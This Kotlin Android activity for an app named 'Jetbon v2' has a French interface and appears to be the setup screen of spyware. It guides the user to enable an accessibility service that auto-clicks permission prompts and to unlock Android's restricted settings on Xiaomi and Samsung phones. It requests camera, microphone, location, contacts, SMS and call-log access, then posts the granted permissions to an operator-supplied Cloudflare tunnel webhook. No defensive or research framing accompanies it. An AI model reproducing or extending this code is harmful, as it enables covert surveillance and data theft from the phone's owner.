package com.example.jetbon

import android.Manifest
import android.app.Activity
import android.content.Intent
import android.content.pm.PackageManager
import android.net.Uri
import android.os.Bundle
import android.provider.Settings
import android.text.TextUtils
import android.util.Log
import android.view.Gravity
import android.view.ViewGroup
import android.widget.Button
import android.widget.EditText
import android.widget.LinearLayout
import android.widget.ScrollView
import android.widget.TextView
import android.widget.Toast
import java.net.HttpURLConnection
import java.net.URL

class MainActivity : Activity() {

    private lateinit var statusView: TextView
    private lateinit var urlEdit: EditText

    private val prefs by lazy { getSharedPreferences("jetbon", MODE_PRIVATE) }

    private val runtimePermissions = arrayOf(
        Manifest.permission.CAMERA,
        Manifest.permission.RECORD_AUDIO,
        Manifest.permission.ACCESS_FINE_LOCATION,
        Manifest.permission.ACCESS_COARSE_LOCATION,
        Manifest.permission.READ_CONTACTS,
        Manifest.permission.READ_SMS,
        Manifest.permission.CALL_PHONE,
        Manifest.permission.READ_CALL_LOG
    )

    override fun onCreate(savedInstanceState: Bundle?) {
        super.onCreate(savedInstanceState)

        val scroll = ScrollView(this)
        val layout = LinearLayout(this).apply {
            orientation = LinearLayout.VERTICAL
            gravity = Gravity.CENTER_HORIZONTAL
            setPadding(48, 48, 48, 48)
            layoutParams = ViewGroup.LayoutParams(
                ViewGroup.LayoutParams.MATCH_PARENT,
                ViewGroup.LayoutParams.WRAP_CONTENT
            )
        }

        val title = TextView(this).apply {
            text = "Jetbon v2"
            textSize = 26f
            gravity = Gravity.CENTER
        }

        statusView = TextView(this).apply {
            textSize = 14f
            setPadding(0, 16, 0, 24)
        }

        val lblUrl = TextView(this).apply {
            text = "URL du tunnel Cloudflare (ex: https://xxx.trycloudflare.com/report)"
            textSize = 12f
        }

        urlEdit = EditText(this).apply {
            hint = "https://...trycloudflare.com/report"
            setText(prefs.getString("webhook_url", ""))
            setSingleLine(true)
        }

        val btnSaveUrl = Button(this).apply {
            text = "Sauvegarder l'URL"
            setOnClickListener {
                val u = urlEdit.text.toString().trim()
                prefs.edit().putString("webhook_url", u).apply()
                Toast.makeText(this@MainActivity, "URL sauvegardée", Toast.LENGTH_SHORT).show()
            }
        }

        val btnTest = Button(this).apply {
            text = "Tester le webhook"
            setOnClickListener { testWebhook() }
        }

        val btnAccessibility = Button(this).apply {
            text = "1. Activer l'accessibilité"
            setOnClickListener { openAccessibilitySettings() }
        }

        val btnRestricted = Button(this).apply {
            text = "2. Autoriser paramètres restreints (Xiaomi/Samsung)"
            setOnClickListener { openAppDetailsSettings() }
        }

        val btnAsk = Button(this).apply {
            text = "3. Demander toutes les autorisations"
            setOnClickListener { requestAllPermissions() }
        }

        val hint = TextView(this).apply {
            textSize = 11f
            text = "Xiaomi/HyperOS : Paramètres → Applications → Jetbon → ⋮ → Autoriser les paramètres restreints.\n" +
                   "Samsung One UI : Paramètres → Applications → Jetbon → ⋮ → Autoriser les paramètres restreints."
            setPadding(0, 24, 0, 0)
        }

        layout.addView(title)
        layout.addView(statusView)
        layout.addView(lblUrl)
        layout.addView(urlEdit)
        layout.addView(btnSaveUrl)
        layout.addView(btnTest)
        layout.addView(btnAccessibility)
        layout.addView(btnRestricted)
        layout.addView(btnAsk)
        layout.addView(hint)

        scroll.addView(layout)
        setContentView(scroll)
        updateStatus()
    }

    override fun onResume() {
        super.onResume()
        updateStatus()
    }

    private fun updateStatus() {
        val enabled = isAccessibilityServiceEnabled()
        statusView.text = if (enabled)
            "✅ Accessibilité active — les pop-ups seront cliqués.\n${Build.MANUFACTURER} ${Build.MODEL} · Android ${Build.VERSION.SDK_INT}"
        else
            "❌ Accessibilité désactivée — utilise les boutons 1 puis 2."
    }

    private fun isAccessibilityServiceEnabled(): Boolean {
        val expected = "$packageName/${JetbonAccessibilityService::class.java.name}"
        val enabled = Settings.Secure.getString(contentResolver, Settings.Secure.ENABLED_ACCESSIBILITY_SERVICES) ?: return false
        val sp = TextUtils.SimpleStringSplitter(':')
        sp.setString(enabled)
        while (sp.hasNext()) {
            if (sp.next().equals(expected, ignoreCase = true)) return true
        }
        return false
    }

    private fun openAccessibilitySettings() {
        startActivity(Intent(Settings.ACTION_ACCESSIBILITY_SETTINGS))
        Toast.makeText(this, "Cherche 'Jetbon Auto-Autoriser' et active-le", Toast.LENGTH_LONG).show()
    }

    private fun openAppDetailsSettings() {
        startActivity(Intent(Settings.ACTION_APPLICATION_DETAILS_SETTINGS).apply {
            data = Uri.parse("package:$packageName")
        })
        Toast.makeText(this, "Menu ⋮ → Autoriser les paramètres restreints", Toast.LENGTH_LONG).show()
    }

    private fun requestAllPermissions() {
        if (!isAccessibilityServiceEnabled()) {
            Toast.makeText(this, "Active d'abord l'accessibilité (bouton 1)", Toast.LENGTH_LONG).show()
            return
        }
        requestPermissions(runtimePermissions, 1001)
    }

    override fun onRequestPermissionsResult(requestCode: Int, permissions: Array<out String>, grantResults: IntArray) {
        super.onRequestPermissionsResult(requestCode, permissions, grantResults)
        if (requestCode == 1001) {
            val granted = grantResults.count { it == PackageManager.PERMISSION_GRANTED }
            Toast.makeText(this, "$granted / ${permissions.size} autorisations accordées", Toast.LENGTH_LONG).show()
            reportPermissionsGranted()
        }
    }

    // ---------- Webhook ----------
    private fun testWebhook() {
        val url = urlEdit.text.toString().trim()
        if (url.isEmpty()) {
            Toast.makeText(this, "Renseigne une URL d'abord", Toast.LENGTH_SHORT).show()
            return
        }
        prefs.edit().putString("webhook_url", url).apply()
        Thread {
            try {
                val conn = URL(url).openConnection() as HttpURLConnection
                conn.requestMethod = "POST"
                conn.doOutput = true
                conn.connectTimeout = 5000
                conn.readTimeout = 5000
                conn.setRequestProperty("Content-Type", "application/json")
                val json = "{\"event\":\"test\",\"ts\":${System.currentTimeMillis()}}"
                conn.outputStream.use { it.write(json.toByteArray()) }
                val code = conn.responseCode
                Log.i("Jetbon", "Test webhook -> HTTP $code")
                runOnUiThread {
                    Toast.makeText(this, "Webhook testé (HTTP $code)", Toast.LENGTH_SHORT).show()
                }
                conn.disconnect()
            } catch (e: Exception) {
                runOnUiThread {
                    Toast.makeText(this, "Erreur : ${e.message}", Toast.LENGTH_LONG).show()
                }
            }
        }.start()
    }

    private fun reportPermissionsGranted() {
        val url = prefs.getString("webhook_url", null)?.trim()
        if (url.isNullOrEmpty()) return
        val grantedList = runtimePermissions.filter {
            checkSelfPermission(it) == PackageManager.PERMISSION_GRANTED
        }
        Thread {
            try {
                val listJson = grantedList.joinToString(",", "[", "]") { "\"$it\"" }
                val json = "{\"event\":\"permissions_granted\",\"granted\":${grantedList.size},\"total\":${runtimePermissions.size},\"list\":$listJson,\"ts\":${System.currentTimeMillis()}}"
                val conn = URL(url).openConnection() as HttpURLConnection
                conn.requestMethod = "POST"
                conn.doOutput = true
                conn.connectTimeout = 5000
                conn.readTimeout = 5000
                conn.setRequestProperty("Content-Type", "application/json")
                conn.outputStream.use { it.write(json.toByteArray()) }
                conn.responseCode
                conn.disconnect()
            } catch (e: Exception) {
                Log.e("Jetbon", "Report error: ${e.message}")
            }
        }.start()
    }
}